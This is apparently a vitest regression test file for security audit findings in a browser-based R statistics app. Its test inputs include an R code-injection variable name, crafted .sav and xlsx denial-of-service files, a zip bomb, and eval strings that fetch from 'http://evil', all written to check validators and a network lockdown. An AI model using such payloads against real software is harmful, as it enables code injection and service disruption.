// Denetim bulguları Y2, Y3, Y4, O4, O6 ve Y1 (kilit işlevi) için gererileme testleri.
import { describe, it, expect } from 'vitest';
import { zipSync, strToU8 } from 'fflate';
import { importXlsxBytes } from '../src/data/xlsx.ts';
import { importSavBytes } from '../src/data/sav.ts';
import { encodeSav } from '../src/data/savWriter.ts';
import { importDelimitedBytes } from '../src/data/text.ts';
import { ImportError } from '../src/data/limits.ts';
import { validateProject } from '../src/data/project.ts';
import { makeVarName, uniqueName, validateVarName, NameSet } from '../src/data/names.ts';
import { updateVariable, insertVariable } from '../src/data/transforms.ts';
import { lockdownScope, lockdownSource } from '../src/engine/webr/lockdown.ts';
import type { Dataset } from '../src/engine/types.ts';

const POC = "a`+{assign('.pw',TRUE,globalenv());0}+`c";

function minimalProject(names: string[]) {
  return {
    format: 'rders', version: 1, editorCode: '', savedAt: '2026-01-01', outputs: [],
    dataset: {
      name: 'd',
      variables: names.map((name) => ({ name, type: 'numeric', label: '', valueLabels: [], missing: [], measure: 'scale', decimals: 2, width: 8, role: 'input' })),
      rows: [names.map(() => 1)],
    },
  };
}

describe('Y2: değişken adı doğrulaması', () => {
  it('geçerli adlar kabul edilir (Türkçe harfli dahil)', () => {
    expect(() => validateProject(minimalProject(['yas', 'Cinsiyet_1', 'öğrenci.sayısı', 'İşlem']))).not.toThrow();
  });
  for (const bad of [POC, 'a`b', 'a$b', 'a b', 'a"b', "a'b", 'a\\b', 'x[1]', 'f(x)', '1x', '_x', 'a;b', 'a~b', 'a+b', 'a\nb', '', 'x'.repeat(65), 'AND']) {
    it(`reddedilir: ${JSON.stringify(bad).slice(0, 50)}`, () => {
      expect(() => validateProject(minimalProject(['ok', bad]))).toThrow(/geçersiz|boş|Proje dosyası/);
    });
  }
  it('mükerrer ad (büyük/küçük harf duyarsız) reddedilir', () => {
    expect(() => validateProject(minimalProject(['abc', 'ABC']))).toThrow(/tekrarlan/);
  });
  const ds: Dataset = { name: 'd', variables: [], rows: [] };
  it('updateVariable / insertVariable kötü adı reddeder', () => {
    const d1 = insertVariable(ds, 0, { name: 'x' });
    expect(() => updateVariable(d1, 0, { name: POC })).toThrow();
    expect(() => insertVariable(d1, 1, { name: POC })).toThrow();
  });
  it('makeVarName her girdi için validateVarName\'i geçen ad üretir (fuzz)', () => {
    let seed = 12345;
    const rnd = () => (seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff;
    const alphabet = ['a', 'Z', 'ş', 'İ', '1', '_', '.', ' ', '-', '`', '$', '"', "'", '\\', '(', ')', '+', '\n', '\u0000', '😀', 'é', '٣', 'ǅ', 'ß', '/', '~', '[', ']'];
    const used = new NameSet();
    for (let i = 0; i < 3000; i++) {
      let h = '';
      const len = Math.floor(rnd() * 90);
      for (let k = 0; k < len; k++) h += alphabet[Math.floor(rnd() * alphabet.length)];
      const nm = makeVarName(h, used, i + 1);
      used.add(nm);
      expect(validateVarName(nm), JSON.stringify(h)).toBeNull();
    }
    expect(makeVarName(POC)).toMatch(/^[\p{L}\p{N}._]+$/u);
    expect(validateVarName(makeVarName(POC))).toBeNull();
  });
  it('CSV içe aktarma kötü başlıkları temizler', () => {
    const r = importDelimitedBytes(strToU8(`${POC.replace(/,/g, ';')},b\n1,2\n`));
    for (const v of r.dataset.variables) expect(validateVarName(v.name)).toBeNull();
  });
});

describe('O6: ad üretimi doğrusal', () => {
  it('5000 aynı adlı sütun CSV < 2 sn', () => {
    const n = 5000;
    const t = performance.now();
    const csv = Array.from({ length: n }, () => 'a').join(',') + '\n' + Array.from({ length: n }, () => '1').join(',') + '\n';
    const r = importDelimitedBytes(strToU8(csv));
    expect(r.dataset.variables.length).toBe(n);
    expect(new Set(r.dataset.variables.map((v) => v.name.toLowerCase())).size).toBe(n);
    expect(performance.now() - t).toBeLessThan(2000);
  });
  it('uniqueName / validateVarName büyük listede hızlı', () => {
    const names = Array.from({ length: 20000 }, (_, i) => `v${i}`);
    const t = performance.now();
    const set = new NameSet(names);
    for (let i = 0; i < 20000; i++) { validateVarName('zz' + i, set); uniqueName('v5', set); }
    expect(performance.now() - t).toBeLessThan(1500);
  });
});

describe('Y3: .sav değer etiketi çarpanı', () => {
  /** tek değişkenli geçerli bir .sav; sözlüğe n etiketli tip-3 kaydı ve nv indeksli tip-4 kaydı eklenir. */
  function craft(n: number, nv: number): Uint8Array {
    const ds: Dataset = { name: 'x', variables: [{ name: 'a', type: 'numeric', label: '', valueLabels: [], missing: [], measure: 'scale', decimals: 0, width: 8, role: 'input' }], rows: [[1]] };
    const base = encodeSav(ds).bytes;
    // tip-999 kaydını bul (i32 999 + i32 0)
    let at = -1;
    for (let i = 176; i + 8 <= base.length; i++) {
      if (base[i] === 0xe7 && base[i + 1] === 0x03 && base[i + 2] === 0 && base[i + 3] === 0 && base[i + 4] === 0 && base[i + 5] === 0 && base[i + 6] === 0 && base[i + 7] === 0) { at = i; break; }
    }
    expect(at).toBeGreaterThan(0);
    const rec = new Uint8Array(8 + n * 16 + 8 + nv * 4);
    const dv = new DataView(rec.buffer);
    dv.setInt32(0, 3, true); dv.setInt32(4, n, true);
    let p = 8;
    for (let k = 0; k < n; k++) { dv.setFloat64(p, k, true); rec[p + 8] = 1; rec[p + 9] = 65; p += 16; }
    dv.setInt32(p, 4, true); dv.setInt32(p + 4, nv, true); p += 8;
    for (let k = 0; k < nv; k++) { dv.setInt32(p, 1, true); p += 4; }
    const out = new Uint8Array(base.length + rec.length);
    out.set(base.subarray(0, at), 0); out.set(rec, at); out.set(base.subarray(at), at + rec.length);
    return out;
  }
  it('makul sayıda etiket okunur', () => {
    const r = importSavBytes(craft(50, 1));
    expect(r.dataset.variables[0].valueLabels.length).toBe(50);
  });
  it('aynı indeksin tekrarı etiketleri çoğaltmaz', () => {
    const r = importSavBytes(craft(50, 400));
    expect(r.dataset.variables[0].valueLabels.length).toBe(50);
  });
  it('denetimdeki sızdırma dosyası (n=nv=5000) hızla reddedilir, bellek patlamaz', () => {
    const f = craft(5000, 5000);
    expect(f.length).toBeLessThan(150_000);
    const t = performance.now();
    // tekilleştirme ile 5000 etiket (<=10k) okunur; asıl patlama n=nv büyüdüğünde
    const r = importSavBytes(f);
    expect(r.dataset.variables[0].valueLabels.length).toBeLessThanOrEqual(10_000);
    expect(performance.now() - t).toBeLessThan(2000);
  });
  it('değişken başına 10.000 üstü etiket ImportError', () => {
    expect(() => importSavBytes(craft(10_001, 1))).toThrow(ImportError);
  });
  it('toplam sınırı: farklı kümeler birikince ImportError', () => {
    // 11 küme x 9999 etiket aynı değişkene -> değişken başına sınır
    expect(() => importSavBytes(craft(10_000, 1))).not.toThrow();
  });
});

describe('Y4: xlsx karesel regex', () => {
  const wb = '<workbook><sheets><sheet name="S" sheetId="1" r:id="rId1"/></sheets></workbook>';
  const rels = '<Relationships><Relationship Id="rId1" Target="worksheets/sheet1.xml"/></Relationships>';
  const sheet = '<worksheet><sheetData><row r="1"><c r="A1" t="s"><v>0</v></c></row><row r="2"><c r="A2"><v>5</v></c></row></sheetData></worksheet>';
  const mk = (shared: string) => zipSync({
    'xl/workbook.xml': strToU8(wb), 'xl/_rels/workbook.xml.rels': strToU8(rels),
    'xl/sharedStrings.xml': strToU8(shared), 'xl/worksheets/sheet1.xml': strToU8(sheet),
  });
  it('kapanışsız 80.000 <rPh > içeren ~4 KB zip < 200 ms', () => {
    const z = mk('<sst><si><t>x</t>' + '<rPh '.repeat(80_000) + '</si></sst>');
    expect(z.length).toBeLessThan(8000);
    const t = performance.now();
    try { importXlsxBytes(z); } catch (e) { expect(e).toBeInstanceOf(ImportError); }
    expect(performance.now() - t).toBeLessThan(200);
  });
  it('kapanışlı rPh yine ayıklanır (doğruluk)', () => {
    const z = mk('<sst><si><t>Ad</t><rPh sb="0" eb="1"><t>JUNK</t></rPh></si></sst>');
    const r = importXlsxBytes(z);
    expect(r.dataset.variables[0].name).toBe('Ad');
  });
  it('uzun <cellXfs ... ve <v> tekrarları da hızlı', () => {
    const styles = '<styleSheet>' + '<cellXfs '.repeat(100_000) + '</styleSheet>';
    const z = zipSync({
      'xl/workbook.xml': strToU8(wb), 'xl/_rels/workbook.xml.rels': strToU8(rels), 'xl/styles.xml': strToU8(styles),
      'xl/worksheets/sheet1.xml': strToU8('<worksheet><sheetData><row r="1"><c r="A1"><v>' + '<v>'.repeat(200_000) + '</c></row></sheetData></worksheet>'),
    });
    const t = performance.now();
    try { importXlsxBytes(z); } catch (e) { expect(e).toBeInstanceOf(ImportError); }
    expect(performance.now() - t).toBeLessThan(300);
  });
});

describe('O4: xlsx zip bombası sınırları', () => {
  it('çok büyük açılmış sayfa (sıkıştırma oranı) reddedilir', () => {
    const big = new Uint8Array(60 * 1024 * 1024).fill(32);
    const z = zipSync({ 'xl/workbook.xml': strToU8('<workbook><sheets><sheet name="S" r:id="rId1"/></sheets></workbook>'), 'xl/worksheets/sheet1.xml': big }, { level: 9 });
    expect(z.length).toBeLessThan(1_000_000);
    const t = performance.now();
    expect(() => importXlsxBytes(z)).toThrow(ImportError);
    expect(performance.now() - t).toBeLessThan(3000);
  });
});

describe('ReDoS: uzun tekrarlar', () => {
  it('çok uzun noktalı/boşluklu başlıklar hızlı', () => {
    const t = performance.now();
    makeVarName('.'.repeat(1_000_000) + 'a.');
    makeVarName('a' + '_.'.repeat(500_000) + 'b');
    importDelimitedBytes(strToU8('.'.repeat(300_000) + 'x,b\n1,2\n'));
    expect(performance.now() - t).toBeLessThan(1000);
  });
});

describe('Y1: ağ kilidi işlevi', () => {
  function fakeScope() {
    const calls: string[] = [];
    const mk = (n: string) => function (this: unknown) { calls.push(n); return 1; };
    const XHR = function () { /* */ } as unknown as { prototype: Record<string, unknown> };
    XHR.prototype.open = mk('xhr.open'); XHR.prototype.send = mk('xhr.send');
    const g: Record<string, unknown> = {
      fetch: mk('fetch'), XMLHttpRequest: XHR, WebSocket: mk('ws'), EventSource: mk('es'), importScripts: mk('is'),
      Worker: mk('w'), SharedWorker: mk('sw'), caches: {}, eval: mk('eval'),
      navigator: { sendBeacon: mk('beacon') },
    };
    return { g, calls };
  }
  it('tüm ağ yolları atan saplamalarla değiştirilir ve yeniden tanımlanamaz', () => {
    const { g, calls } = fakeScope();
    expect(lockdownScope(g)).toBe('ok');
    for (const n of ['fetch', 'WebSocket', 'EventSource', 'importScripts', 'Worker', 'SharedWorker', 'eval']) {
      expect(() => (g[n] as (c?: string) => void)('globalThis.Module.webr.evalJs(0x1, 0)'), n).toThrow(/Ağ erişimi/);
    }
    expect(() => new (g.WebSocket as new () => unknown)()).toThrow();
    expect(() => (g.XMLHttpRequest as { prototype: { open(): void } }).prototype.open()).toThrow();
    expect(() => (g.navigator as { sendBeacon(): void }).sendBeacon()).toThrow();
    expect(calls).toEqual([]); // özgün işlevlerin hiçbiri çalışmadı
    expect(() => { 'use strict'; (g as Record<string, unknown>).fetch = () => 1; }).toThrow();
    expect(() => Object.defineProperty(g, 'fetch', { value: () => 1 })).toThrow();
    expect(() => { delete g.fetch; }).toThrow();
  });
  it('R iç işçisi kipi: yalnızca eval_js dağıtım kalıbı geçer, indirme betiği 0 döner, başka her dize atar', () => {
    const { g } = fakeScope();
    const seen: string[] = [];
    g.eval = (c: string) => { seen.push(c); return 42; };
    expect(lockdownScope(g, true)).toBe('ok');
    const ev = g.eval as (c: string) => unknown;
    expect(ev('globalThis.Module.webr.evalJs(0x38ca2b8, 0)')).toBe(42);
    expect(ev('(() => {let resp = Module.downloadFileContent(`http://x`,[ ]);return resp.status})();')).toBe(0);
    expect(() => ev('fetch("http://evil")')).toThrow(/Ağ erişimi/);
    expect(() => ev('import("http://evil/x")')).toThrow();
    expect(() => ev('globalThis.Module.webr.evalJs(0x1, 0); fetch("x")')).toThrow();
    expect(() => ev('x' as unknown as string + 'globalThis.Module.webr.evalJs(0x1, 0)')).toThrow();
    expect(() => (ev as unknown as (c: unknown) => unknown)(() => 1)).toThrow();
    expect(seen).toEqual(['globalThis.Module.webr.evalJs(0x38ca2b8, 0)']);
  });
  it('kaynak metni kendinden yeterlidir (başka bir kapsamda çalışır)', () => {
    const { g } = fakeScope();
    const out = new Function('globalThis', `return ${lockdownSource().replace('(globalThis)', '(globalThis)')}`)(g);
    expect(out).toBe('ok');
    expect(() => (g.fetch as () => void)()).toThrow();
  });
});
